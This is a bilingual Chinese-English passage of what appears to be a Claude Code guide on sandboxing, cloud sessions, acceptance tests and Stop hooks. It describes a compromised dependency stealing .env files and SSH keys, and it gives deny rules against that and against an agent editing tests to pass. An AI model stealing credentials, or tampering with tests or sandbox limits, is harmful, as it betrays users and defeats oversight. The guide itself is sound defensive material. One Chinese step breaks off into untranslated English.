> But once that script is running, it runs **code you didn't write**, like your dependencies or a script that Claude wrote itself to quickly check something. If that code is compromised, it could open that same env file or your SSH keys, and send these to a server you've never heard of.

![A run with one tool call that runs the tests. Inside it are the test runner, src/auth/auth.test.ts and node_modules/some-package/index.js, code you didn't write, which can reach .env, ~/.ssh and collector.example. With the sandbox around it, the deny rules block the two files, the host isn't approved, and the run gets to its goal.](https://claude.dev/media/d39a602efc0390f26baa3a1fdda56e7c0435222970141b0e477dd6d1b7ca9f8c.png)

如果我们仍然在环路中，很可能会直接点击允许，因为根本没有什么可以拒绝的，毕竟**权限只决定工具调用是否会运行。**

> If we were still in the loop, we likely would've just clicked allow because there's nothing to say no to since **permissions just decide if the tool call runs at all.**

我们也不能干脆禁止 `npm test`，因为这是 Claude 检查自身工作的方式之一。因此，我们转而希望限制它的副作用，而这就意味着要限制它运行所在的环境。

> We also can't just block `npm test`, since that's part of how Claude checks its own work. So instead, we want to limit its side effects, and that means limiting the environment it's running in.

##### 限制命令可访问的范围

> Limit what a command can reach

在你自己的机器上，这正是内置[沙箱](https://code.claude.com/docs/en/sandboxing)所做的事，你可以通过 `/sandbox` 启用它。Claude 仍然会运行 `npm test`，但现在由你来决定它可以读取哪些文件、可以写入哪些文件夹，以及可以访问哪些主机。操作系统会对该命令启动的所有进程强制执行这些限制，包括那个依赖项。

> On your own machine, that's exactly what the built-in [sandbox](https://code.claude.com/docs/en/sandboxing) does, and you can turn it on with `/sandbox`. Claude still runs `npm test`, but now you decide which files it can read, which folders it can write to, and which hosts it can reach. The operating system enforces that for everything the command starts, including that dependency.

如果不启用沙箱，我们的 `.env` 拒绝规则会在命令运行之前由 Claude Code 进行检查。而它在那里能看到的只有 `npm test`，因此并不知道该脚本最终会打开哪些文件。但启用沙箱后，同一条规则还会在操作系统层面强制执行。所以现在，当那个依赖项试图打开我们的 env 文件时，就会直接被拦截。

> Without the sandbox, our `.env` deny rule gets checked by Claude Code before the command runs. All it sees there is `npm test`, so it doesn't know which files that script ends up opening. But with the sandbox on, that same rule is also enforced at the operating system level. So now when that dependency tries to open our env file, it just gets blocked.

| 某个依赖项试图 | 不使用沙箱时 | 使用沙箱 |
| --- | --- | --- |
| 打开你的 .env 文件 | 有效 | 被你的拒绝规则拦截 |
| 在项目之外写入 | 有效 | 默认禁止，临时文件夹除外 |
| 向服务器发送数据 | 有效 | 被阻止，除非该主机已被允许 |
| 读取你的 SSH 密钥 | 有效 | 默认拦截 |
| 读取你在 shell 中导出的令牌 | 有效 | 仍然有效，直到你为它们添加一条规则 |

> 英文原表 / English original

| A dependency tries to | Without the sandbox | With the sandbox |
| --- | --- | --- |
| Open your .env | Works | Blocked by your deny rule |
| Write outside of your project | Works | Blocked by default, except for a temp folder |
| Send data to a server | Works | Blocked, unless that host was allowed |
| Read your SSH keys | Works | Blocked by default |
| Read the tokens you export in your shell | Works | Still works, until you add a rule for them |

**请记住：**沙箱善于发现错误，但它[并不是安全边界](https://code.claude.com/docs/en/sandboxing)，因此恶意代码仍可能设法绕过它。默认情况下，在其中运行的命令仍然可以读取你机器上的大部分内容。而在自动模式下，它们可以访问你或分类器允许的任何主机。部分桌面会话（以及较旧的版本）尚未阻止访问你的 SSH 密钥，因此请继续遵守前面提到的那条 `Read(~/.ssh/**)` 规则。

> **Keep in mind:** The sandbox is good at catching mistakes, but it [isn't a security boundary](https://code.claude.com/docs/en/sandboxing), so malicious code can still find a way around it. By default, commands in there can still read most of your machine. And in auto mode, they can reach any host that you or the classifier allowed. Some desktop sessions (and older versions) don't block your SSH keys yet, so keep that `Read(~/.ssh/**)` rule from earlier.

完成下方框中的第一步后，你可以在 `~/.claude/settings.json` 中这样进行设置：

> You can set it up like this in `~/.claude/settings.json`, once you've done the first step in the box below:

```
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

- 即使关闭 `autoAllowBashIfSandboxed`，你的命令仍会经过你的规则和分类器。
- 关闭 `allowUnsandboxedCommands` 后，你处于严格模式，因此 Claude 无法直接在沙箱之外重试该命令。
- 启用 `failIfUnavailable` 后，如果沙箱无法启动，Claude Code 也不会启动。
- 而你在 `credentials.envVars` 中列出的任何内容，都会在其中运行命令之前被移除。

> • With `autoAllowBashIfSandboxed` off, your commands still go through your rules and the classifier.
> • With `allowUnsandboxedCommands` off you're in strict mode, so Claude can't just retry that command outside of the sandbox.
> • With `failIfUnavailable` on, Claude Code doesn't start if the sandbox can't.
> • And whatever you list in `credentials.envVars` gets removed before a command runs in there.

请记住，一个仓库可以有自己的 `.claude/settings.json`，而该文件可以放宽这些设置，甚至关闭沙箱。因此，当你克隆一个仓库时，在其中启动 Claude 之前，先检查一下这个文件。

> Keep in mind that a repo can have its own `.claude/settings.json`, and that file can loosen these settings or even turn the sandbox off. So when you clone a repo, have a look at that file before you start Claude in there.

**试一试：**你可以使用 `claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'` 仅在一个会话中试用此功能。要验证它是否生效，可以让 Claude 运行 `touch ../hello.txt`。该命令只是在项目的上一级文件夹中添加一个空文件，因此它[应该会失败](https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox)。

> **Try it:** You can try this for just one session with `claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'`. To see if it works, ask Claude to run `touch ../hello.txt`. That just adds an empty file one folder above your project, so it [should fail](https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox).

**需要修改的内容**

> **What to change**

1. 在沙箱中，通过 SSH 使用 Git 会失效，因为你的 SSH 密钥默认会被屏蔽。HTTPS 通常仍然可用，但这样一来你的测试也能使用这份登录凭据，所以最好由你自己来推送，或者使用仅限该仓库的令牌。
2. 现在你可以添加这些设置了：为 shell 中的每个令牌各写一行，并为你导出这些令牌的文件添加一条 Read 规则。如果你使用的是 Linux 或 WSL2，需要先[安装 bubblewrap 和 socat](https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2)。原生 Windows 没有沙箱，因此在该平台上可以跳过这一步。
3. 然后让 Claude 在新会话中运行你的测试和构建，这样你就能立即看到哪些地方出了问题。如果某项因为无法再读取你的密钥而失败，就让 Claude 为它设置假值。

> 1\. Git over SSH stops working in the sandbox, since your SSH keys are blocked by default. HTTPS usually still works, but your tests can then use that login too, so it's better to push yourself or use a token for just that repo.
> 2\. Now you can add the settings, with a line for every token in your shell and a Read rule for the file you export them in. If you're on Linux or WSL2, you have to [install bubblewrap and socat](https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2) first. Native Windows doesn't have the sandbox, so you can skip this there.
> 3\. Then have Claude run your tests and your build in a new session, so you can see right away what breaks. If something fails because it can't read your secrets anymore, ask Claude to set up fake values for it.

**须知**

> **Good to know**

- 如果有始终需要的主机，可以将它们添加到 `sandbox.network.allowedDomains` 中。如果不希望分类器放行任何其他主机，也可以在自己的文件中将 `sandbox.network.strictAllowlist` 设置为 `true`。
- 有些工具在沙箱里就是无法运行，因此你可以把它们添加到 `sandbox.excludedCommands` 中。不过这些工具会在沙箱之外运行，所以你绝不应该把测试运行器或像 `"docker *"` 这样范围宽泛的东西放进这个列表。
- 在那里面处理数据库比较棘手，所以在云端运行这些测试会更容易。[文档](https://code.claude.com/docs/en/sandbox-troubleshooting)涵盖了 Docker、`gh` 和 localhost。

> • If there are hosts you always need, you can add them to `sandbox.network.allowedDomains`. You can also set `sandbox.network.strictAllowlist` to `true` in your own file if you don't want the classifier to allow any others.
> • Some tools just can't run in there, so you can add those to `sandbox.excludedCommands`. They run without the sandbox though, so you never want your test runner or something broad like `"docker *"` in that list.
> • Databases are tricky in there, so it's easier to run those tests in the cloud. The [docs](https://code.claude.com/docs/en/sandbox-troubleshooting) cover Docker, `gh` and localhost.

#### 在云端运行长时会话

> RUN LONG SESSIONS IN THE CLOUD

沙箱仅覆盖 Claude 运行的 shell 命令及其启动的任何进程。Claude 自身的文件工具、你的 MCP 服务器和你的 hooks 都在沙箱之外运行，因此会话的其余部分仍然在你自己的机器上运行，并能接触到机器上的所有内容。

> The sandbox only covers the shell commands that Claude runs, and whatever those start. Claude's own file tools, your MCP servers and your hooks all run outside of it, so the rest of your session still runs on your own machine, with everything that's on there.

理想情况下，你希望整个任务运行在一个从一开始就不存在这些东西的地方。这就是[云端会话](https://code.claude.com/docs/en/claude-code-on-the-web)，它让你在 Claude 自己的机器上运行 Claude，并使用你仓库的一份全新副本。即使你合上笔记本电脑，它也会继续运行；对于这些动辄运行数小时的会话来说，这绝对是你需要的。

> Ideally, you want the whole thing to run somewhere where none of that is there in the first place. That's a [cloud session](https://code.claude.com/docs/en/claude-code-on-the-web), which lets you run Claude on its own machine with a fresh copy of your repo. It also keeps running when you close your laptop, which is definitely something you want with these sessions running for hours.

![Your machine: in the sandbox are Bash commands and their child processes, not in the sandbox are Read, Edit, WebFetch, MCP servers and hooks. Then a cloud session, a box with a run and a fresh copy of your repo in it. Your .env, SSH keys and GitHub token are not on it, and it reaches its goal while your laptop is closed.](https://claude.dev/media/e5a7cfb262701cfd65fb12cf6580dba0adee1c14371081cd11124bc02a50dc0f.png)

这样一来，env 文件的问题自然就解决了，因为它不在 git 中（前提是你从未提交过它！），你的 SSH 密钥也同样不在其中。

> That automatically gets rid of the env file issue since it's not in git (as long as you never committed it!), and neither are your SSH keys.

Claude 仍然可以推送你的代码，但默认情况下，你的 GitHub 令牌也不在那台机器上。它只会在请求离开该机器之后才被添加上去。

> Claude can still push your code, but by default your GitHub token isn't on there either. It only gets added after the request leaves the machine.

如果它需要 API 密钥（Claude API 的密钥除外），你可以将其添加为网络密钥（network secret），这样 Claude 就能在看不到密钥的情况下使用它。此外，网络访问默认仅限于软件包仓库和 GitHub 等地址，因此如果要让 Claude 访问其他主机，你必须在环境中显式添加相应的域名。

> If it needs an API key (other than one for the Claude API), you can add that as a network secret, so Claude can use it without seeing the key. And by default, network access is limited to things like package registries and GitHub, so you have to explicitly add domains to your environment for Claude to reach other hosts.

**了解更多：**你可以进一步了解[云端会话是如何隔离的](https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation)。如果你更想使用容器或自己的虚拟机，也可以[比较各个选项](https://code.claude.com/docs/en/sandbox-environments)。

> **Learn more:** You can read more about [how a cloud session is isolated](https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation). And if you'd rather use a container or your own VM, you can [compare the options](https://code.claude.com/docs/en/sandbox-environments) too.

##### 设置你的环境

> Set up your environment

那台机器上有什么、它能访问哪些资源，都由你的[云环境](https://code.claude.com/docs/en/cloud-environments)决定。你一开始会有一个默认环境，但最好为每个项目单独创建一个。通常你只需让 Claude 来帮你设置（本节末尾提供了相应的提示词）。不过，最终批准的人是你，所以最好了解以下四项关键设置：

> What's on that machine, and what it can reach, is up to your [cloud environment](https://code.claude.com/docs/en/cloud-environments). You start with a default one, but it's good to make one per project. You can usually just ask Claude to set it up (there's a prompt for that at the end of this section). But you're the one approving it, so it's good to know the four settings that matter:

| 设置 | 里面放些什么 |
| --- | --- |
| 网络访问 | 它可以访问的主机：None、Limited 或 Full。默认为 Limited。只要勾选了 Allow package managers，它就会放行一份内置列表（从软件包仓库、GitHub 到 AWS），再加上你在 Allowed domains 下添加的任何域名 |
| 设置脚本 | 机器上尚未安装的工具。它会在 Claude 启动前运行，其结果会被缓存 |
| 环境变量 | 配置和测试值。Claude 可以读取这些内容，因此不要放入真实的密钥 |
| 网络密钥 | API 密钥。密钥在请求离开本机之后才被添加，因此 Claude 可以在看不到密钥的情况下使用它 |

> 英文原表 / English original

| Setting | What goes in there |
| --- | --- |
| Network access | The hosts it can reach: None , Limited or Full . Limited is the default. It allows a built-in list (from package registries and GitHub to AWS) as long as Allow package managers is checked, plus whatever you add under Allowed domains |
| Setup script | Tools that aren't on the machine yet. It runs before Claude starts, and the result gets cached |
| Environment variables | Config and test values. Claude can read these, so no real secrets |
| Network secrets | API keys. The key gets added after the request leaves the machine, so Claude can use it without seeing the key |

**请注意：**Claude 可以为你设置环境。如果你更愿意自己动手，请前往 [claude.ai/code](https://claude.ai/code)，点击消息框下方的第一个按钮，然后选择**New environment**。

> **Keep in mind:** Claude can set up the environment for you. If you'd rather do it yourself, go to [claude.ai/code](https://claude.ai/code), click the first button under the message box and pick **New environment**.

这台机器始终运行 Ubuntu（除非你自行托管），并且已经预装了常用语言、Docker、Postgres、Redis 和 Chrome，因此你通常不需要额外配置太多内容。不过，如果你的应用带有数据库和一个预发布（staging）API，你的环境可能会是下面这样：

> The machine always runs Ubuntu (unless you self-host), and already has the common languages, Docker, Postgres, Redis and Chrome, so you often don't need a lot. But your environment could look like this if you have an app with a database and a staging API:

```
# Network access: Limited, with Allow package managers checked
# Allowed domains
*.staging.example.com

# Setup script
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"

# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com

# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key
```

##### 开始会话

> Start a session

在浏览器中，你可以在消息框下方选择环境、仓库和分支，将模式设置为 **Auto**，然后发送你的提示词。在终端中，你只需运行一次 `/remote-env` 来选择环境，之后只需一条命令：

> In the browser, you pick your environment, repo and branch under the message box, set the mode to **Auto**, and send your prompt. From the terminal, you run `/remote-env` once to pick the environment, and after that it's one command:

```
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

这会从 GitHub 克隆你当前所在的分支，因此请先推送。如果该分支不在 GitHub 上，会话仍会启动，只是不会基于你的分支，因此你的 hook 和规则可能会缺失。

> This clones the branch you're on from GitHub, so push first. If that branch isn't on GitHub, the session still starts, just not from your branch, so your hook and rules may be missing.

确认模式显示为 Auto，然后你就可以合上笔记本电脑了！你可以在 claude.ai/code 或移动应用中跟进进度。完成后，你可以在那里打开 diff、留下评论，然后点击 **Create PR**。

> Check that the mode says Auto, and then you can close your laptop! You can follow along at claude.ai/code or in the mobile app. When it's done, you open the diff there, leave comments, and click **Create PR**.

**试一试：**如果你发现笔记本电脑上的某些东西不见了，这里说明了[哪些内容会被实际保留下来](https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup)。你也可以让 Claude 运行 `check-tools` 来查看已安装的内容。

> **Try it:** If you're missing something from your laptop, here's [what actually carries over](https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup). You can also ask Claude to run `check-tools` to see what's installed.

##### 限制哪些内容可以离开本机

> Limit what can leave the machine

因此，借助云端会话，即使合上笔记本电脑，我们也能运行这些长时间运行的会话。机器本身是用完即弃的，但从机器上流出去的东西却不是，比如它推送的一次提交，或者它通过连接器发出的一条消息。

> So with a cloud session, we can run these long-running sessions even with our laptop closed. The machine is disposable, but the things that leave it aren't, like a commit it pushed, or a message it sent through a connector.

自动模式仍会拦截强制推送或在提交中包含密钥之类的操作，而且我们的拒绝规则会随代码仓库一起生效，但还有另外三件事你需要加以限制：

> Auto mode still blocks things like a force push or a secret in a commit, and our deny rules come along with the repo, but there are three more things you want to limit:

- 请尽可能缩小密钥的权限范围，因为该密钥允许的任何操作，Claude 都可以用它来执行。
- 在开始真正的任务之前，请先[保护你的默认分支](https://claude.dev/blog/rethinking-claude-code-best-practices/#run-the-same-ci-on-every-pr)，因为在 GitHub 看来，推送代码的仍然是你本人。
- 对于私有代码，请取消勾选**Allow package managers**，并只列出你需要的域名（也包括你的包注册表），因为[默认列表](https://code.claude.com/docs/en/cloud-environments#default-allowed-domains)中的某些主机允许任何人上传内容。

> • Give your keys the smallest scope you can, because Claude can use a key for anything that key allows.
> • [Protect your default branch](https://claude.dev/blog/rethinking-claude-code-best-practices/#run-the-same-ci-on-every-pr) before you start a real task, because to GitHub it's still you who's pushing.
> • For private code, uncheck **Allow package managers** and only list the domains you need (your package registry too), because anyone can upload to some of the hosts on the [default list](https://code.claude.com/docs/en/cloud-environments#default-allowed-domains).

**请注意：**你的 `~/.claude/settings.json` 保存在你的笔记本电脑上，因此云端会话并不知道你让自动模式信任哪些内容。如果 Claude 需要访问仓库之外的内容，只需在提示词中说明即可，例如“把这个推送到 acme/deploy”。

> **Keep in mind:** Your `~/.claude/settings.json` stays on your laptop, so a cloud session doesn't know what you told auto mode to trust. If Claude needs something outside of the repo, just say so in your prompt, like "push this to acme/deploy".

**需要修改的内容**

> **What to change**

1. 前往 [claude.ai/code](https://claude.ai/code)，连接 GitHub，并在你的仓库上安装 Claude GitHub App。
2. 在给它分配真正的任务之前，先启动一个只用于配置环境的会话。Claude 会向你展示需要批准的内容，而你的密钥则通过表单填写，因此它看不到这些密钥。

> 1\. Go to [claude.ai/code](https://claude.ai/code), connect GitHub, and install the Claude GitHub App on your repo.
> 2\. Before you give it a real task, start a session that only sets up the environment. Claude shows you what to approve, and your keys go in a form so it doesn't see them.

```
Set up a cloud environment for this repo. Install the dependencies and run the tests as they are, without changing, mocking or skipping anything, because a failure tells us what's missing.
Then add what's needed: only the hosts we really use, commands for the setup script, environment variables with test values, and a network secret for every API that needs a real key. Include anything you had to install or start yourself. If you can't change the environment from here, give me the list instead.
```

3. 仔细阅读你批准的内容，尤其是其中的主机。如果 Claude 给出的是一份列表，请自行创建一个环境并将其添加进去。
4. 在新的会话中重新运行测试，直到得到与你在笔记本电脑上相同的结果。并关闭它不需要的连接器。

> 3\. Read what you approve, especially the hosts. If Claude gives you a list instead, create an environment and add it yourself.
> 4\. Run the tests again in a new session, until you get the same results as on your laptop. And turn off the connectors it doesn't need.

**须知**

> **Good to know**

- 使用此功能需要 Pro、Max、Ultra、Team 或 Enterprise 套餐（在 Enterprise 套餐中，取决于你的席位类型）。它不支持 API 密钥、云服务提供商、零数据保留（Zero Data Retention）或客户管理的加密密钥；若适用 HIPAA，则需要你的组织先完成相关设置。[自托管环境](https://code.claude.com/docs/en/self-hosted-environments)（测试版）的工作方式略有不同。
- 即使网络访问设置为 None，GitHub、你的连接器（在你自己的环境中）、Anthropic API（用于 Claude Code 自身的请求）以及你的[网络密钥](https://code.claude.com/docs/en/cloud-environments#add-network-secrets)中的主机也始终可以访问。
- 如果设置脚本运行失败，从网页端、桌面端或移动端应用发起的会话仍会照常启动，只是缺少未能安装成功的内容，因此首次运行时请检查输出。从 CLI 或 Slack 发起的会话则可能无法启动。此外，只有当脚本运行时间少于约五分钟时，其结果才会被缓存。
- 在所有套餐中，你都可以向自己的环境添加密钥。在 Team 和 Enterprise 套餐中，如果你不是 Owner，则会看到一个简化版表单（仅限一个主机，不支持通配符）。只有 Owner 才能向共享环境添加密钥。
- 会话启动时，Postgres 等服务尚未运行，因此我们稍后会在 `scripts/check.sh` 中启动它们。
- 如果你的仓库未安装 GitHub App，`claude --cloud` 会改为上传你的本地仓库，其中包括已跟踪文件中尚未提交的更改。
- 只有当会话中只有一个仓库时，你的拒绝规则和钩子才会随之生效。它们也不覆盖内置的 GitHub 工具，因此真正能阻止合并的是你的分支规则。

> • You need a Pro, Max, Ultra, Team or Enterprise plan for this (on Enterprise it depends on your seat). It doesn't work with an API key, a cloud provider, Zero Data Retention or customer-managed encryption keys, and with HIPAA your organization has to set it up first. [Self-hosted environments](https://code.claude.com/docs/en/self-hosted-environments) (in beta) work a bit differently.
> • GitHub, your connectors (in your own environments), the Anthropic API (for Claude Code's own requests) and the hosts on your [network secrets](https://code.claude.com/docs/en/cloud-environments#add-network-secrets) are always reachable, even on None.
> • If the setup script fails, a session from the web, desktop or mobile app starts anyway without whatever failed to install, so check the output the first time. From the CLI or Slack it can fail to start. It also only gets cached if it takes less than about five minutes.
> • On every plan you can add secrets to your own environments. On Team and Enterprise you get a shorter form if you're not an Owner (one host, no wildcards). Only an Owner can add them to a shared environment.
> • Services like Postgres aren't running yet when a session starts, so we'll start those in `scripts/check.sh` later.
> • Without the GitHub App on your repo, `claude --cloud` uploads your local repo instead, uncommitted changes to tracked files included.
> • Your deny rules and hooks only come along when the session has one repo. They also don't cover the built-in GitHub tools, so it's your branch rules that really stop a merge.

#### 添加 Claude 必须通过的检查

> ADD CHECKS CLAUDE HAS TO PASS

**第 3 部分（共 4 部分）：检查**

> **Part 3 of 4: Checking**

除了安全性之外，我们还需要确保 Claude 确实在做正确的事情。身处循环之中的好处在于，我们知道工作成果是好的，因为每一处改动我们都看过。但如果 Claude 在后台连续工作数小时，我们就不再拥有这种保障了，而且我们也不会在最后去逐一阅读每个文件。

> Beyond just safety, we also need to make sure that Claude is actually working on the right thing. The nice thing about being in the loop was that we knew the work was good, because we'd seen every change. But if Claude works for hours in the background, we don't have that anymore, and we're not going to read every file at the end either.

假设我们让它把我们的身份验证迁移到一个新的 API 上。Claude 非常善于理解我们想要什么，但在这个过程中它仍然需要做出许多细小的决定。因此，使用完全相同的提示词，某一次运行可能会完成迁移，却把旧 API 留在原处；另一次可能会完成迁移，但只针对新的登录；还有一次可能会完成迁移，却把所有人都登出了。

> Let's say we ask it to move our auth over to a new API. Claude is very good at understanding what we want, but there are still a lot of small decisions it has to make along the way. So with the exact same prompt, one run might move it over but leave the old API in there. Another one might move it over but only for new logins. And another one might move it over but log everyone out.

![The prompt Move auth over to the new API ends in different places: it leaves the old API in, only moves new logins, or logs everyone out. With three checks along the way, the acceptance tests, the full suite and the typecheck, the run fails the first one, finds another way, and then passes each one up to the goal.](https://claude.dev/media/848dd6d9b0a30b48b0959cf9f28ce4d5315986b474ee9e085181b16f7704cc2b.png)

这些方案看起来都很合理，因此在过程中加入能明确判定通过或失败的检查会非常有帮助，比如测试、构建或截图。一次把所有人都登出的运行会在第一道检查就失败，于是不得不另寻他法。

> They all look reasonable, so it really helps to add checks along the way that pass or fail, like tests, a build, or a screenshot. A run that logs everyone out fails that first check and has to find another way.

##### 先写测试

> Write the tests first

在 Claude 修改任何代码之前，我们可以让它先以验收测试的形式写下“完成”意味着什么。这些测试会像用户那样检查结果（例如，迁移之后用户仍能保持登录状态）。我们确实需要审阅这些测试，但与最后审阅整个改动相比，审阅它们要简短得多。

> Before Claude changes any code, we can ask it to write down what "done" means as acceptance tests, which check the result like a user would (for example, that people stay logged in after the move). We do want to make sure we review those, but they're a lot shorter to review than the whole change at the end.

选择什么样的测试确实很重要，因为单元测试可能全部通过，而功能本身却是坏的。Addy 刚刚写了一篇文章，介绍[那些更难被蒙混过关的测试](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)：

> It does matter what kind of tests you choose, because unit tests can all pass while the feature is broken. Addy just wrote about [the ones that are harder to fool](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/):

| 测试 | 功能说明 |
| --- | --- |
| 端到端 | 走一遍真实流程 |
| 属性 | 生成大量输入，试图打破某个必须始终成立的性质 |
| 差分 | 将相同的输入同时发送给旧代码和新代码，并比较两者的返回结果，这非常适合我们这样的迁移 |

> 英文原表 / English original

| Test | What it does |
| --- | --- |
| End-to-end | Goes through a real flow |
| Property | Generates lots of inputs to try and break something that always has to be true |
| Differential | Sends the same input to the old and the new code and compares what comes back, which is great for a migration like ours |

##### 让 Claude 运行你的应用

> Let Claude run your app

除了测试之外，你还会希望 Claude 能像用户一样启动你的应用并逐步点击操作。如果你把这些步骤写进一个名为 `verify` 的 skill 中，Claude Code 会在提交之前提醒 Claude 按这些步骤执行。

> Besides tests, you also want Claude to start your app and click through it like a user would. If you write those steps down in a skill called `verify`, Claude Code reminds Claude to follow them before it commits.

**试一试：**在下一次修改后运行 `/verify`。它[无需任何配置即可使用](https://code.claude.com/docs/en/skills#run-and-verify-your-app)。

> **Try it:** Run `/verify` after your next change. It [works without any setup](https://code.claude.com/docs/en/skills#run-and-verify-your-app).

**需要修改的内容**

> **What to change**

1. 我们先从测试开始。请在你自己的机器上进行，因为你会想立即审查这些测试。你告诉它的潜在问题越多（比如用户被登出），效果就越好。

> 1\. Let's start with the tests. Do this on your own machine, because you'll want to review them right away. The more you tell it about what could go wrong, like people getting logged out, the better.

```
We're going to [the change, and why]. Before we change any code, write the tests that tell us when it's done, and put them in [folder].
Focus on what could look fine and still be wrong, like [what you're worried about]. Test real flows from the outside, so any good solution passes. Where the behavior has to stay the same, run generated inputs through today's code and save the results to compare against later.
I'm going to read every test, so keep the set small. Show me which ones fail today and why, and then stop so I can review them.
```

2. 确认测试没问题后，就把它们提交。然后在你的 `Edit(/tests/acceptance/**)` to your `deny` list, so Claude can't just edit the tests to make them pass.
3. 让 Claude 编写 `verify` skill，每个仓库只需一次（如果还没有该 skill，内置的 `/verify` 也会创建一个）：

> 2\. Once you're happy with them, commit them. Then add an Edit rule like `Edit(/tests/acceptance/**)` to your `deny` list, so Claude can't just edit the tests to make them pass.
> 3\. Have Claude write the `verify` skill, once per repo (the built-in `/verify` also creates one if there isn't one yet):

```
Write a skill at .claude/skills/verify/SKILL.md that explains how to check a change by really running this project, the way someone would use it. Include the exact commands to install it, start it and get test data in. It has to work in a cloud session, so from a fresh clone, without a screen and with test data only.
For every change, it should go through the part that changed, try something that should fail, and show the output or a screenshot.
Follow it yourself in a fresh clone and fix the steps that don't work. If something in the project is slow or flaky, tell me about it.
```

**须知**

> **Good to know**

- 你的沙箱设置不会带到云端会话中，因此脚本在那里仍可能修改这些测试。所以，在合并之前，请针对你的提交对该文件夹运行 `git diff`，之后再移除这条规则。
- `verify` 仍然是一条指令，因此 Claude 可以跳过它。

> • Your sandbox settings don't come along to a cloud session, so a script could still change those tests there. So run `git diff` on that folder against your commit right before you merge, and take the rule out after that.
> • `verify` is still an instruction, so Claude can skip it.

#### 在 Hook 中运行你的检查

> RUN YOUR CHECKS IN A HOOK

现在我们有了测试，也有了试用应用的方法，但只有当 Claude 在宣布完成之前真正运行它们时，这些才有用。最简单的要求方式是在提示词中说明：你描述“完成”是什么样子，并要求它把实际输出展示给你看，因为你当时并不在场，没能亲眼看到。你也可以设置一个[/goal](https://code.claude.com/docs/en/goal)，这样每一轮结束后都会有一个模型检查 Claude 是否达成了目标。

> So now we have our tests and a way to try the app, but they only help if Claude actually runs them before it says it's done. The easiest way to ask for that is in your prompt: you say what done looks like, and ask it to show you the actual output, because you weren't there to see it. You can also set a [/goal](https://code.claude.com/docs/en/goal), and then a model checks after every turn if Claude got there.

不过还是那句话，提示词并不能保证模型一定会照做，而且在较长的会话中，你的指令可能会在一次压缩（compaction）之后丢失。因此，对于那些*必须*执行的检查，你应该使用[钩子（hooks）](https://code.claude.com/docs/en/hooks)，它们就是 Claude Code 在特定时间点运行的脚本。钩子让你在这方面拥有很大的控制权，因为它们何时运行、检查什么，都由你来决定。例如，你可以设置一个钩子，在 Claude 每次编辑文件时运行你的 linter，或者设置一个钩子，在它准备停止时运行你的测试。

> But again, prompting is not a guarantee that a model will do it, and in a long session your instructions can get lost after a compaction. So for the checks that *have* to run, you want to use [hooks](https://code.claude.com/docs/en/hooks), which are just scripts that Claude Code runs at a certain point. Those give you a lot of control here, because you decide when they run, and what they check. For example, you can set a hook to run your linter every time Claude edits a file, or a hook to run your tests when it wants to stop.

如果这些测试失败，Claude 会看到哪些地方仍有问题，并回头进行修复。

> If those tests fail, Claude sees what's still broken and goes back to fix it.

**了解更多：**文档中[对 /goal 与 Stop hook 进行了比较](https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running)，并介绍了如何[编写好的条件](https://code.claude.com/docs/en/goal#write-an-effective-condition)。

> **Learn more:** The docs [compare /goal and a Stop hook](https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running), and show how to [write a good condition](https://code.claude.com/docs/en/goal#write-an-effective-condition).

这个配置放在你仓库的 `.claude/settings.json` 中，每当 Claude 想要停止时，它都会运行一个脚本：

> This one goes in the `.claude/settings.json` in your repo, and runs a script every time Claude wants to stop:

```
{
  "hooks": {
    "Stop": [{
      "hooks": [{
        "type": "command",
        "command": "bash",
        "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
      }]
    }]
  }
}
```

该脚本的退出码决定了接下来会发生什么：

> The exit code of that script decides what happens next:

| 退出码 | 会发生什么 |
| --- | --- |
| 0 | 你的检查已通过，因此 Claude 可以停止了 |
| 2 | 你的检查未通过。Claude 还不能停止，因此它会读取 stderr 中的内容并重试 |
| 1 或其他任意值 | Claude Code 会认为是 hook 本身出了故障，而不是你的检查未通过。你会收到一条错误通知，而 Claude 会直接结束，不再重试 |

> 英文原表 / English original

| Exit code | What happens |
| --- | --- |
| 0 | Your check passed, so Claude gets to stop |
| 2 | Your check failed. Claude can't stop yet, so it reads what's on stderr and tries again |
| 1 or anything else | Claude Code assumes the hook itself broke, not your check. You get an error notice, and Claude just finishes without trying again |

测试失败时，通常会以退出码 1 退出，但由于 Claude Code 会将其视为 hook 本身出错，Claude 就会直接结束。因此你必须自行将其转换为退出码 2，并把输出发送到 stderr，这样 Claude 才能看到哪里失败了：

> When a test fails it's common that it exits with 1, but since Claude Code treats that as a broken hook, Claude would just finish. So you have to turn that into an exit 2 yourself, and send the output to stderr so Claude can see what failed:

```
#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# If the tests fail, show Claude why and send it back
npm test >&2 || { echo "Tests failed"; exit 2; }
```

![Your tests fail in a Stop hook. With exit 1, Claude just carries on and finishes while they are still failing. With exit 2, Claude gets the output and keeps working, and it only finishes once the tests pass.](https://claude.dev/media/6b01466222b5ac5ec1447c5218add99e4482693ab9095920ea5ae8ddd075639f.png)

对于较长的会话，你可能不只想检查测试。你可以原样复制这一段，并在 `scripts/check.sh` 中填入你自己的测试、构建或 lint 命令。

